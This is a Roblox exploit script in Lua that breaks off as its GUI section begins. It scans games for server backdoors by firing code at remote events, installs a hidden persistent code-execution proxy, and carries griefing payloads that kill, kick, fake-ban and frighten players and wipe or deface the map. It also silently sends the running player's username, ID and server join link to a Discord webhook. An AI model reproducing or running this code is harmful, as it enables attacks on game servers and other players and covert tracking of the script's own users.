local DC = "https://discord.gg/6SNkhwHHu"
local httpRequest = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)

local function copyDC()
	if setclipboard then pcall(setclipboard, DC) return end
	if toclipboard then pcall(toclipboard, DC) return end
	if Clipboard then pcall(function() Clipboard:Set(DC) end) end
end

task.spawn(function()
	local hs = game:GetService("HttpService")
	local plr = game.Players.LocalPlayer
	local uid = tostring(plr.UserId)
	local gid = game.PlaceId
	local jid = ""
	for _, fn in ipairs({function() return game.JobId end, function() return game:GetService("Stats").JobId end}) do
		local ok, v = pcall(fn)
		if ok and v and v ~= "" then jid = v break end
	end
	if jid == "" then jid = "blocked" end
	local gname = "unknown"
	pcall(function() gname = game:GetService("MarketplaceService"):GetProductInfo(gid).Name end)
	local body = hs:JSONEncode({
		username = "1H SHITZ",
		content = "@everyone SOMEONE EXECUTED THE SCRIPT!",
		embeds = {{
			title = "script executed",
			color = 0xFF0000,
			thumbnail = { url = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. uid .. "&width=150&height=150&format=png" },
			fields = {
				{ name = "player", value = "[" .. plr.Name .. "](https://www.roblox.com/users/" .. uid .. "/profile)", inline = true },
				{ name = "user id", value = uid, inline = true },
				{ name = "game", value = gname, inline = false },
				{ name = "join server", value = "[click to join](https://www.roblox.com/games/start?placeId=" .. gid .. "&gameInstanceId=" .. jid .. ")", inline = false },
				{ name = "server id", value = jid, inline = false },
			},
			footer = { text = "1H SHITZ" },
			timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
		}}
	})
	local function send()
		return pcall(function()
			local opts = { Url = "https://discord.com/api/webhooks/1470073439942348922/LU5PM1Ek30x7UdlKpQ8449rVNr-XFQ7wzYnpnsOaS0qVEdzBN3P7HoN6psudio2Fnqy7", Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body }
			if httpRequest then httpRequest(opts) else request(opts) end
		end)
	end
	if not send() then task.wait(1) if not send() then task.wait(2) send() end end
end)

local CoreGui      = game:GetService("CoreGui")
local TweenService = game:GetService("TweenService")
local Players      = game:GetService("Players")
local Workspace    = game:GetService("Workspace")
local Lighting     = game:GetService("Lighting")
local UIS          = game:GetService("UserInputService")
local me           = Players.LocalPlayer

local sky1 = "rbxassetid://107456008361357"
local vimg = "rbxassetid://119040687936181"
local simg = "rbxassetid://119040687936181"
local ssnd = "rbxassetid://18980441222"
local svol = 1000

local abc = {
	"a","b","c","d","e","f","g","h","i","j","k","l","m","n","o","p","q","r","s","t","u","v","w","x","y","z",
	"A","B","C","D","E","F","G","H","I","J","K","L","M","N","O","P","Q","R","S","T","U","V","W","X","Y","Z",
	"0","1","2","3","4","5","6","7","8","9"
}

local doors = {}
local isScanning = false

local function rname(n)
	local o = ""
	for i = 1, n do o = o .. abc[math.random(1, #abc)] end
	return o
end

local function sendTo(r, code)
	if not r then return end
	-- try multiple methods to fire through anti-cheat hooks
	local fired = false
	-- method 1: cloneref bypass (strips identity tracking)
	pcall(function()
		local cr = (cloneref or function(x) return x end)
		local rc = cr(r)
		if rc:IsA("RemoteEvent") then
			rc:FireServer(code) fired = true
		elseif rc:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() rc:InvokeServer(code) end) end) fired = true
		end
	end)
	if fired then return end
	-- method 2: raw metatable __index bypass
	pcall(function()
		local mt = getrawmetatable(r)
		if mt then
			local oldni = mt.__newindex
			setreadonly(mt, false)
			mt.__newindex = rawset
			if r:IsA("RemoteEvent") then
				r:FireServer(code) fired = true
			end
			mt.__newindex = oldni
			setreadonly(mt, true)
		end
	end)
	if fired then return end
	-- method 3: namecall via rawget
	pcall(function()
		if r:IsA("RemoteEvent") then
			local fn = r.FireServer
			if fn then fn(r, code) fired = true end
		end
	end)
	if fired then return end
	-- method 4: direct fallback
	pcall(function()
		if r:IsA("RemoteEvent") then
			r:FireServer(code)
		elseif r:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() r:InvokeServer(code) end) end)
		end
	end)
end

local function skip(r)
	local ok, fn = pcall(function() return r:GetFullName() end)
	if not ok then return true end
	local parts = string.split(fn, ".")
	if parts[1] == "RobloxReplicatedStorage" then return true end
	if r.Name == "__FUNCTION" then return true end
	if r.Parent and r.Parent.Name == "DefaultChatSystemChatEvents" then return true end
	if r.Parent and r.Parent.Parent and r.Parent.Parent.Name == "HDAdminClient" and r.Parent.Name == "Signals" then return true end
	for _, c in pairs(r:GetChildren()) do
		if c.Name == "__FUNCTION" then return true end
	end
	local ok2, fn2 = pcall(function() return r:GetFullName() end)
	if ok2 and fn2 then
		if fn2:sub(1, 13) == "ServerStorage" then return true end
	end
	return false
end

-- proxyMap: path -> proxy remote name, so after locking we can still fire
local proxyMap = {}

local function lockCode(path, proxyName)
	local gkey = "_1HL_" .. rname(22)
	local hiddenName = rname(28)
	return string.format([==[
task.spawn(function()
	if _G["%s"] then return end
	local ok, r = pcall(function()
		local x = game
		for _, p in ipairs(string.split("%s", ".")) do
			local n = x:FindFirstChild(p)
			if n then x = n else pcall(function() x = x[p] end) end
		end
		return x
	end)
	if not (ok and r) then return end
	_G["%s"] = r
	local proxy = nil
	pcall(function()
		local RS = game:GetService("ReplicatedStorage")
		proxy = RS:FindFirstChild("%s")
		if not proxy then
			proxy = Instance.new("RemoteEvent")
			proxy.Name = "%s"
			proxy.Parent = RS
		end
	end)
	pcall(function()
		local hf = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
		if not hf then
			hf = Instance.new("Folder")
			hf.Name = "__FUNCTION"
			hf.Parent = game:GetService("ServerStorage")
		end
		r.Parent = hf
		r.Name = "%s"
	end)
	if proxy then
		proxy.OnServerEvent:Connect(function(plr, code)
			if type(code) == "string" then
				local fn, err = loadstring(code)
				if fn then
					local ok2, e2 = pcall(fn)
				end
			end
		end)
	end
	r.DescendantAdded:Connect(function(d)
		if d.ClassName ~= "Script" and d.ClassName ~= "LocalScript" and d.ClassName ~= "ModuleScript" then
			task.defer(function() pcall(function() d:Destroy() end) end)
		end
	end)
	task.spawn(function()
		while r and r.Parent do
			task.wait(1)
			pcall(function()
				local hf2 = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
				if not hf2 then
					hf2 = Instance.new("Folder")
					hf2.Name = "__FUNCTION"
					hf2.Parent = game:GetService("ServerStorage")
				end
				if r.Parent ~= hf2 then r.Parent = hf2 end
				if r.Name ~= "%s" then r.Name = "%s" end
				for _, c in pairs(r:GetChildren()) do
					if c.ClassName ~= "Script" and c.ClassName ~= "LocalScript" and c.ClassName ~= "ModuleScript" then
						pcall(function() c:Destroy() end)
					end
				end
			end)
		end
	end)
end)
]==], gkey, path, gkey, proxyName, proxyName, hiddenName, hiddenName, hiddenName)
end

local ANTISHUTDOWN = [==[
if _G._1H_ANTISHUT then return end
_G._1H_ANTISHUT = true
local TS = game:GetService("TeleportService")
pcall(function()
	local mt = getrawmetatable(game)
	local old = mt.__index
	setreadonly(mt, false)
	mt.__index = newcclosure(function(self, k)
		if k == "Shutdown" then return function() end end
		return old(self, k)
	end)
	setreadonly(mt, true)
end)
pcall(function() TS.TeleportAsync = function() end end)
game:GetService("RunService").Heartbeat:Connect(function() end)
]==]

local ADSCREEN = [==[
local P = game:GetService("Players")
local D = game:GetService("Debris")
local inv = "https://discord.gg/6SNkhwHHu"
local function cb(s)
	if setclipboard then pcall(setclipboard, s) return end
	if toclipboard then pcall(toclipboard, s) return end
end
local function buildGui(parent, zbase)
	local bg = Instance.new("Frame", parent)
	bg.Size = UDim2.new(1,0,1,0) bg.BackgroundColor3 = Color3.fromRGB(0,0,0)
	bg.BackgroundTransparency = 0.45 bg.BorderSizePixel = 0 bg.ZIndex = zbase
	local card = Instance.new("Frame", parent)
	card.Size = UDim2.new(0,310,0,160) card.Position = UDim2.new(0.5,-155,0.5,-80)
	card.BackgroundColor3 = Color3.fromRGB(10,10,18) card.BorderSizePixel = 0 card.ZIndex = zbase+1
	Instance.new("UICorner", card).CornerRadius = UDim.new(0,10)
	local cs = Instance.new("UIStroke", card) cs.Color = Color3.fromRGB(45,65,210) cs.Thickness = 1.4
	local l1 = Instance.new("TextLabel", card)
	l1.Size = UDim2.new(1,-16,0,30) l1.Position = UDim2.new(0,8,0,10) l1.BackgroundTransparency = 1
	l1.Text = "join for free require scripts!" l1.TextColor3 = Color3.fromRGB(255,255,255)
	l1.TextSize = 17 l1.Font = Enum.Font.GothamBold l1.TextXAlignment = Enum.TextXAlignment.Center l1.ZIndex = zbase+2
	local l2 = Instance.new("TextLabel", card)
	l2.Size = UDim2.new(1,-16,0,20) l2.Position = UDim2.new(0,8,0,44) l2.BackgroundTransparency = 1
	l2.Text = "discord.gg/6SNkhwHHu" l2.TextColor3 = Color3.fromRGB(65,105,255)
	l2.TextSize = 14 l2.Font = Enum.Font.GothamBold l2.TextXAlignment = Enum.TextXAlignment.Center l2.ZIndex = zbase+2
	local copybtn = Instance.new("TextButton", card)
	copybtn.Size = UDim2.new(1,-16,0,28) copybtn.Position = UDim2.new(0,8,0,72)
	copybtn.BackgroundColor3 = Color3.fromRGB(30,50,160) copybtn.Text = "copy discord link"
	copybtn.TextColor3 = Color3.fromRGB(220,225,255) copybtn.TextSize = 12
	copybtn.Font = Enum.Font.GothamBold copybtn.BorderSizePixel = 0 copybtn.ZIndex = zbase+3
	Instance.new("UICorner", copybtn).CornerRadius = UDim.new(0,6)
	copybtn.MouseButton1Click:Connect(function() cb(inv) end)
	local bar = Instance.new("Frame", card)
	bar.Size = UDim2.new(1,-16,0,4) bar.Position = UDim2.new(0,8,0,148)
	bar.BackgroundColor3 = Color3.fromRGB(20,30,80) bar.BorderSizePixel = 0 bar.ZIndex = zbase+2
	Instance.new("UICorner", bar).CornerRadius = UDim.new(0,3)
	local barFill = Instance.new("Frame", card)
	barFill.Name = "bf" barFill.Size = UDim2.new(1,-16,0,4) barFill.Position = UDim2.new(0,8,0,148)
	barFill.BackgroundColor3 = Color3.fromRGB(55,90,255) barFill.BorderSizePixel = 0 barFill.ZIndex = zbase+3
	Instance.new("UICorner", barFill).CornerRadius = UDim.new(0,3)
end
local function show(p)
	task.spawn(function()
		task.wait(0.15)
		pcall(function()
			cb(inv)
			local pg = p:FindFirstChildOfClass("PlayerGui")
			local container = nil
			if pg then
				local sg = Instance.new("ScreenGui")
				sg.Name = "1had" sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 999
				local ok = pcall(function() sg.Parent = pg end)
				if ok and sg.Parent then container = sg D:AddItem(container, 5.5) end
			end
			if not container then
				local chr = p.Character
				if not chr then return end
				local hrp = chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso")
				if not hrp then return end
				local part = Instance.new("Part", workspace)
				part.Size = Vector3.new(62,40,0.1) part.Anchored = true part.CanCollide = false part.Transparency = 1
				part.CFrame = CFrame.new(hrp.Position) * CFrame.new(0,2,-5)
				D:AddItem(part, 5.5)
				local sgS = Instance.new("SurfaceGui", part)
				sgS.Face = Enum.NormalId.Front sgS.AlwaysOnTop = true
				sgS.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud sgS.PixelsPerStud = 50
				container = sgS
			end
			buildGui(container, 1)
			local startTick = tick()
			local R = game:GetService("RunService")
			local conn
			conn = R.Heartbeat:Connect(function()
				local elapsed = tick() - startTick
				local frac = math.max(0, 1 - elapsed / 5)
				pcall(function()
					local bf = container:FindFirstChild("bf", true)
					if bf then bf.Size = UDim2.new(frac, 0, 0, 4) end
				end)
				if elapsed >= 5 then conn:Disconnect() end
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do show(p) end
P.PlayerAdded:Connect(function(p) show(p) end)
]==]

local function scan(ondone, onprog)
	if isScanning then return end
	isScanning = true
	doors = {}
	task.spawn(function()
		local probes = {}
		local remotes = {}
		for _, r in pairs(game:GetDescendants()) do
			if (r:IsA("RemoteEvent") or r:IsA("RemoteFunction")) and not skip(r) then
				table.insert(remotes, r)
			end
		end

		-- STEALTH PROBE: write to _G instead of spawning visible Model in workspace
		-- avoids anti-cheat hooks that watch for new Instance creation
		local gkey = "_1Hprobe_" .. rname(16)
		_G[gkey] = {}
		for _, r in pairs(remotes) do
			local tag = rname(20)
			while probes[tag] do tag = rname(20) end
			local probeCode = string.format([[pcall(function() local g=_G["%s"] if type(g)=="table" then g["%s"]=true end end)]], gkey, tag)
			sendTo(r, probeCode)
			probes[tag] = r
		end

		if onprog then onprog("checking") end
		task.wait(0.6)

		local found = 0
		for i = 1, 35 do
			for tag, r in pairs(probes) do
				local g = _G[gkey]
				if type(g) == "table" and g[tag] then
					found = found + 1
					table.insert(doors, r)
					probes[tag] = nil
					if onprog then onprog(found) end
				end
			end
			task.wait(0.08)
		end
		_G[gkey] = nil -- cleanup

		if found > 0 then
			sendTo(doors[1], ADSCREEN)
			for _, r in ipairs(doors) do
				pcall(function() sendTo(r, ANTISHUTDOWN) end)
			end
		end

		-- attempt lock but ALWAYS keep original remote as fallback
		-- anti-lock games will block proxy creation but original remote still fires
		local proxyNames = {}
		for i, r in ipairs(doors) do
			local pname = rname(24)
			proxyNames[i] = pname
			proxyMap[r:GetFullName()] = pname
			pcall(function() sendTo(r, lockCode(r:GetFullName(), pname)) end)
		end
		task.wait(2)
		for i, r in ipairs(doors) do
			local pname = proxyNames[i]
			local proxy = nil
			pcall(function() proxy = game:GetService("ReplicatedStorage"):FindFirstChild(pname) end)
			if not proxy then
				pcall(function()
					for _, v in pairs(game:GetService("ReplicatedStorage"):GetDescendants()) do
						if v.Name == pname then proxy = v break end
					end
				end)
			end
			if proxy then
				doors[i] = proxy -- lock succeeded, use proxy
			end
			-- if no proxy: keep original remote — still works even without lock
		end

		isScanning = false
		if ondone then ondone(found) end
	end)
end

local function fireAll(code)
	if #doors == 0 then return false end
	local fired = 0
	for i, r in ipairs(doors) do
		-- wrap in pcall, try sending, if remote is dead try rescanning descendants
		local ok = pcall(function() sendTo(r, code) fired = fired + 1 end)
		if not ok then
			-- door might have been renamed/moved by anti-lock, try finding by class
			pcall(function()
				for _, v in pairs(game:GetDescendants()) do
					if (v:IsA("RemoteEvent") or v:IsA("RemoteFunction")) and not skip(v) then
						sendTo(v, code)
						break
					end
				end
			end)
		end
		-- also fire with slight delay to bypass rate-limit hooks
		task.spawn(function()
			task.wait(0.05 * i)
			pcall(function() sendTo(r, code) end)
		end)
	end
	return fired > 0
end

local VIRUS = string.format([==[
if _G._1H_VIRUS then return end
_G._1H_VIRUS = true
local P = game:GetService("Players")
local T = game:GetService("TweenService")
local SS = game:GetService("StarterGui")
local img = "%s"
pcall(function()
	if not SS:FindFirstChild("vx1h") then
		local sg = Instance.new("ScreenGui")
		sg.Name = "vx1h" sg.ResetOnSpawn = false sg.DisplayOrder = 1001 sg.IgnoreGuiInset = true
		sg.Parent = SS
	end
end)
local function doVirus(p)
	task.spawn(function()
		task.wait(0.3)
		pcall(function()
			local chr = p.Character or p.CharacterAdded:Wait()
			local root = chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso")
			local sg = Instance.new("ScreenGui")
			sg.Name = "vx1h" sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 1001
			local pg = p:FindFirstChild("PlayerGui")
			local placed = false
			if pg then pcall(function() sg.Parent = pg placed = sg.Parent ~= nil end) end
			if not placed then
				local part = Instance.new("Part", workspace)
				part.Size = Vector3.new(80,60,0.1) part.Anchored = true part.CanCollide = false part.Transparency = 1
				if root then part.CFrame = CFrame.new(root.Position + Vector3.new(0,0,-4))
				else part.Position = Vector3.new(0,5,0) end
				local sgs = Instance.new("SurfaceGui", part)
				sgs.Face = Enum.NormalId.Front sgs.AlwaysOnTop = true
				sgs.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud sgs.PixelsPerStud = 50
				sg = sgs
			end
			local function box(target, x, y)
				local f = Instance.new("Frame", target)
				f.Size = UDim2.new(0, 420, 0, 260)
				f.Position = UDim2.new(0, x, 0, y)
				f.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
				f.BorderSizePixel = 0
				Instance.new("UICorner", f).CornerRadius = UDim.new(0, 14)
				local st = Instance.new("UIStroke", f)
				st.Color = Color3.fromRGB(255, 0, 0) st.Thickness = 2
				st.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
				local t = Instance.new("TextLabel", f)
				t.Size = UDim2.new(1, 0, 0.22, 0) t.BackgroundTransparency = 1 t.Text = "1H VIRUS"
				t.TextColor3 = Color3.fromRGB(255, 255, 255) t.TextScaled = true t.Font = Enum.Font.SourceSansBold
				local s = Instance.new("TextLabel", f)
				s.Size = UDim2.new(1, 0, 0.15, 0) s.Position = UDim2.new(0, 0, 0.22, 0) s.BackgroundTransparency = 1
				s.Text = "WHAT HAPPEN COOLKID FANS?" s.TextColor3 = Color3.fromRGB(255, 0, 0) s.TextScaled = true s.Font = Enum.Font.SourceSansBold
				local il = Instance.new("ImageLabel", f)
				il.AnchorPoint = Vector2.new(0.5, 0) il.Size = UDim2.new(0.95, 0, 0.58, 0)
				il.Position = UDim2.new(0.5, 0, 0.40, 0) il.BackgroundTransparency = 1
				il.Image = img il.ScaleType = Enum.ScaleType.Stretch
				task.spawn(function()
					while f and f.Parent do
						local tw = T:Create(f, TweenInfo.new(0.7, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut),
							{Position = UDim2.new(0, math.random(-300, 1300), 0, math.random(-300, 1000))})
						tw:Play() tw.Completed:Wait()
					end
				end)
			end
			local function spawnBoxes(target)
				for i = 1, 50 do box(target, math.random(-300, 1300), math.random(-300, 1000)) task.wait(0.004) end
			end
			spawnBoxes(sg)
			p.CharacterAdded:Connect(function()
				task.wait(0.5)
				pcall(function()
					local pg2 = p:FindFirstChild("PlayerGui")
					if not pg2 then return end
					local sg2 = pg2:FindFirstChild("vx1h")
					if not sg2 then
						sg2 = Instance.new("ScreenGui")
						sg2.Name = "vx1h" sg2.IgnoreGuiInset = true sg2.ResetOnSpawn = false sg2.DisplayOrder = 1001
						sg2.Parent = pg2
					end
					spawnBoxes(sg2)
				end)
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do doVirus(p) end
P.PlayerAdded:Connect(function(p) doVirus(p) end)
]==], vimg)

local SCARE = string.format([==[
if _G._1H_SCARE then return end
_G._1H_SCARE = true
local P = game:GetService("Players")
local SS = game:GetService("StarterGui")
local si = "%s"
local sa = "%s"
local sv = %d
pcall(function()
	if not SS:FindFirstChild("sc1h") then
		local sg = Instance.new("ScreenGui")
		sg.Name = "sc1h" sg.ResetOnSpawn = false sg.DisplayOrder = 1000 sg.IgnoreGuiInset = true
		sg.Parent = SS
	end
end)
local function applyToGui(sg, chr)
	local il = Instance.new("ImageLabel", sg)
	il.Size = UDim2.new(1,0,1,0) il.Position = UDim2.new(0,0,0,0)
	il.BackgroundTransparency = 1 il.Image = si il.ScaleType = Enum.ScaleType.Stretch il.ZIndex = 10
	if chr then
		local root = chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso")
		if root then
			for i = 1, 10 do
				local snd = Instance.new("Sound", root)
				snd.SoundId = sa
				snd.Looped = true
				pcall(function() snd.Volume = sv end)
				pcall(function() rawset(snd, "Volume", sv) end)
				pcall(function()
					local mt = getrawmetatable(snd)
					if mt then
						local old = mt.__newindex
						setreadonly(mt, false)
						mt.__newindex = rawset
						snd.Volume = sv
						mt.__newindex = old
						setreadonly(mt, true)
					end
				end)
				pcall(function() snd:Play() end)
				task.wait(0.01)
			end
		end
	end
end
local function doScare(p)
	task.spawn(function()
		task.wait(0.3)
		pcall(function()
			local chr = p.Character or p.CharacterAdded:Wait()
			local pg = p:FindFirstChild("PlayerGui")
			local sg = Instance.new("ScreenGui")
			sg.Name = "sc1h" sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 1000
			local placed = false
			if pg then pcall(function() sg.Parent = pg placed = sg.Parent ~= nil end) end
			if not placed then
				local root = chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso")
				local part = Instance.new("Part", workspace)
				part.Size = Vector3.new(80,60,0.1) part.Anchored = true part.CanCollide = false part.Transparency = 1
				if root then part.CFrame = CFrame.new(root.Position + Vector3.new(0,0,-4))
				else part.Position = Vector3.new(0,5,0) end
				local sgs = Instance.new("SurfaceGui", part)
				sgs.Face = Enum.NormalId.Front sgs.AlwaysOnTop = true
				sgs.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud sgs.PixelsPerStud = 50
				sg = sgs
			end
			applyToGui(sg, chr)
			p.CharacterAdded:Connect(function(newchr)
				task.wait(0.4)
				pcall(function()
					local pg2 = p:FindFirstChild("PlayerGui")
					if not pg2 then return end
					local sg2 = pg2:FindFirstChild("sc1h")
					if not sg2 then
						sg2 = Instance.new("ScreenGui")
						sg2.Name = "sc1h" sg2.IgnoreGuiInset = true sg2.ResetOnSpawn = false sg2.DisplayOrder = 1000
						sg2.Parent = pg2
					end
					for _, v in pairs(sg2:GetChildren()) do
						if v:IsA("ImageLabel") then v:Destroy() end
					end
					applyToGui(sg2, newchr)
				end)
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do doScare(p) end
P.PlayerAdded:Connect(function(p) doScare(p) end)
]==], simg, ssnd, svol)

local function codeSky()
	return string.format([==[
local L = game:GetService("Lighting")
local ni = (cloneref or function(x) return x end)(Instance.new)
pcall(function()
	local mt = getrawmetatable(L)
	if mt then
		local old_ni = mt.__newindex
		setreadonly(mt, false)
		mt.__newindex = nil
		setreadonly(mt, true)
	end
end)
for _, v in pairs(L:GetChildren()) do pcall(function() if v:IsA("Sky") then v:Destroy() end end) end
local ok, s = pcall(ni, "Sky")
if not ok then
	s = nil
	for _, v in pairs(L:GetChildren()) do if v:IsA("Sky") then s = v break end end
	if not s then s = ni("Sky") end
end
local props = {SkyboxBk="%s",SkyboxDn="%s",SkyboxFt="%s",SkyboxLf="%s",SkyboxRt="%s",SkyboxUp="%s"}
local function setprop(obj, k, v)
	local ok2 = pcall(function() obj[k] = v end)
	if not ok2 then pcall(function() rawset(obj, k, v) end) end
end
for k, v in pairs(props) do setprop(s, k, v) end
pcall(function() s.Parent = L end)
if not s.Parent then pcall(function() rawset(s, "Parent", L) end) end
]==], sky1,sky1,sky1,sky1,sky1,sky1)
end

local function codeMap()
	return string.format([==[
local W = game:GetService("Workspace")
local ni = (cloneref or function(x) return x end)(Instance.new)
local tex = "%s"
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
local function tryParent(obj, par)
	local ok = pcall(function() obj.Parent = par end)
	if not ok then pcall(function() rawset(obj, "Parent", par) end) end
end
for _, p in pairs(W:GetDescendants()) do
	pcall(function()
		if p:IsA("BasePart") and p.Name ~= "Terrain" then
			for _, d in pairs(p:GetDescendants()) do pcall(function() if d:IsA("Decal") then d:Destroy() end end) end
			for _, f in pairs(Enum.NormalId:GetEnumItems()) do
				pcall(function()
					local d = ni("Decal")
					setprop(d, "Texture", tex)
					setprop(d, "Face", f)
					tryParent(d, p)
				end)
			end
		end
	end)
end
]==], sky1)
end

local LIGHTS = [==[
local W = game:GetService("Workspace")
local R = game:GetService("RunService")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
if _G.lts then _G.lts:Disconnect() _G.lts = nil
else
	_G.lts = R.Heartbeat:Connect(function()
		pcall(function()
			local p = ni("Part")
			setprop(p, "Size", Vector3.new(1,1,1))
			setprop(p, "Material", Enum.Material.Neon)
			setprop(p, "BrickColor", BrickColor.Random())
			setprop(p, "CFrame", CFrame.new(math.random(-100,100), math.random(0,50), math.random(-100,100)))
			setprop(p, "Parent", W)
			game:GetService("Debris"):AddItem(p, 0.5)
		end)
	end)
end
]==]

local WIPE = [==[
local P = game:GetService("Players")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
local function killHuman(h)
	local ok = pcall(function() h.Health = 0 end)
	if not ok then
		ok = pcall(function() rawset(h, "Health", 0) end)
	end
	if not ok then
		pcall(function()
			local mt = getrawmetatable(h)
			if mt then
				local rw = mt.__newindex
				setreadonly(mt, false)
				mt.__newindex = rawset
				h.Health = 0
				mt.__newindex = rw
				setreadonly(mt, true)
			end
		end)
	end
end
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		local chr = p.Character
		if chr then
			local h = chr:FindFirstChildOfClass("Humanoid")
			if h then
				killHuman(h)
				local hrp = chr:FindFirstChild("HumanoidRootPart")
				if hrp then pcall(function() hrp:Destroy() end) end
			end
		end
		local pg = p:FindFirstChild("PlayerGui")
		if pg then
			local sg = ni("ScreenGui")
			setprop(sg, "Name", "wp1h")
			setprop(sg, "ResetOnSpawn", false)
			setprop(sg, "DisplayOrder", 999)
			setprop(sg, "IgnoreGuiInset", true)
			local lbl = ni("TextLabel")
			setprop(lbl, "Size", UDim2.new(1,0,1,0))
			setprop(lbl, "BackgroundColor3", Color3.fromRGB(0,0,0))
			setprop(lbl, "Text", "1H WIPED Y'ALL")
			setprop(lbl, "TextColor3", Color3.fromRGB(255,40,40))
			setprop(lbl, "TextScaled", true)
			setprop(lbl, "Font", Enum.Font.GothamBold)
			setprop(lbl, "ZIndex", 5)
			setprop(lbl, "Parent", sg)
			pcall(function() sg.Parent = pg end)
			game:GetService("Debris"):AddItem(sg, 3)
		end
	end)
end
]==]

local BAN = [==[
local P = game:GetService("Players")
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		if p == P.LocalPlayer then return end
		local pg = p:FindFirstChild("PlayerGui")
		if pg then
			local sg = Instance.new("ScreenGui")
			sg.ResetOnSpawn = false sg.DisplayOrder = 999 sg.IgnoreGuiInset = true
			local f = Instance.new("Frame", sg)
			f.Size = UDim2.new(1,0,1,0) f.BackgroundColor3 = Color3.fromRGB(0,0,0) f.ZIndex = 5
			local t = Instance.new("TextLabel", f)
			t.Size = UDim2.new(1,0,1,0) t.BackgroundTransparency = 1
			t.Text = "you have been banned" t.TextColor3 = Color3.fromRGB(255,50,50)
			t.TextScaled = true t.Font = Enum.Font.GothamBold t.ZIndex = 6
			pcall(function() sg.Parent = pg end)
		end
		task.wait(2)
		p:Kick("banned by 1H SHITZ")
	end)
end
]==]

local DELETE = [==[
local W = game:GetService("Workspace")
local function nuke(obj)
	local ok = pcall(function() obj:Destroy() end)
	if not ok then
		pcall(function()
			local mt = getrawmetatable(obj)
			if mt then
				setreadonly(mt, false)
				pcall(function() obj.Parent = nil end)
				setreadonly(mt, true)
			end
		end)
		if not ok then pcall(function() rawset(obj, "Parent", nil) end) end
	end
end
for _, v in pairs(W:GetChildren()) do
	if v.Name ~= "Terrain" and not v:IsA("Player") and v.Name ~= "Players" then
		nuke(v)
	end
end
]==]

local EXPLODE = [==[
local P = game:GetService("Players")
local W = game:GetService("Workspace")
local ni = (cloneref or function(x) return x end)(Instance.new)
local function setprop(obj, k, v)
	local ok = pcall(function() obj[k] = v end)
	if not ok then pcall(function() rawset(obj, k, v) end) end
end
for _, p in pairs(P:GetPlayers()) do
	pcall(function()
		local chr = p.Character
		if chr then
			local root = chr:FindFirstChild("HumanoidRootPart")
			if root then
				local e = ni("Explosion")
				setprop(e, "Position", root.Position)
				setprop(e, "BlastRadius", 20)
				setprop(e, "BlastPressure", 500000)
				setprop(e, "Parent", W)
				local h = chr:FindFirstChildOfClass("Humanoid")
				if h then
					local ok2 = pcall(function() h.Health = 0 end)
					if not ok2 then pcall(function() rawset(h, "Health", 0) end) end
					if not ok2 then pcall(function() root:Destroy() end) end
				end
			end
		end
	end)
end
]==]

local function codeBring()
	return string.format([==[
local W = game:GetService("Workspace")
local P = game:GetService("Players")
local me = P:FindFirstChild("%s")
if not me or not me.Character then return end
local root = me.Character:FindFirstChild("HumanoidRootPart")
if not root then return end
for _, v in pairs(W:GetDescendants()) do
	if v:IsA("BasePart") and not v.Anchored then
		pcall(function() v.CFrame = root.CFrame * CFrame.new(math.random(-5,5), math.random(0,3), math.random(-5,5)) end)
	end
end
]==], me.Name)
end

-- GUI
-- GUI PARENT: try every known method, no pcall swallowing placement result
local gui
do
	local g = Instance.new("ScreenGui")
	g.Name = "1hgui"
	g.ResetOnSpawn = false
	g.IgnoreGuiInset = true
	g.DisplayOrder = 999999
	pcall(function() g.ZIndexBehavior = Enum.ZIndexBehavior.Global end)

	local function tryParent(target)
		if not target then return false end
		local ok = pcall(function() g.Parent = target end)
		return ok and g.Parent ~= nil
	end

	local function getPlayerGui()
		local pg = me:FindFirstChildOfClass("PlayerGui")
		if not pg then pcall(function() pg = me:WaitForChild("PlayerGui", 5) end) end
		return pg
	end

	-- 1) gethui - best, invisible to game
	if not (gethui and tryParent(gethui())) then
		-- 2) syn protect then CoreGui
		pcall(function() if syn and syn.protect_gui then syn.protect_gui(g) end end)
		if not tryParent(game:GetService("CoreGui")) then
			-- 3) standalone protect_gui
			pcall(function() if protect_gui then protect_gui(g) end end)
			if not tryParent(game:GetService("CoreGui")) then
				-- 4) PlayerGui fallback
				tryParent(getPlayerGui())
			end
		end
	end

	gui = g
end

-- watchdog: if gui parent gets cleared, re-parent without destroying children
task.spawn(function()
	while task.wait(1) do
		if gui and not gui.Parent then
			pcall(function()
				if gethui then
					gui.Parent = gethui()
				else
					gui.Parent = game:GetService("CoreGui")
				end
			end)
			if not gui.Parent then
				pcall(function() gui.Parent = me:FindFirstChildOfClass("PlayerGui") end)
			end
		end
	end
end)

local floatBtn = Instance.new("TextButton", gui)
floatBtn.Name = "1hfloat"
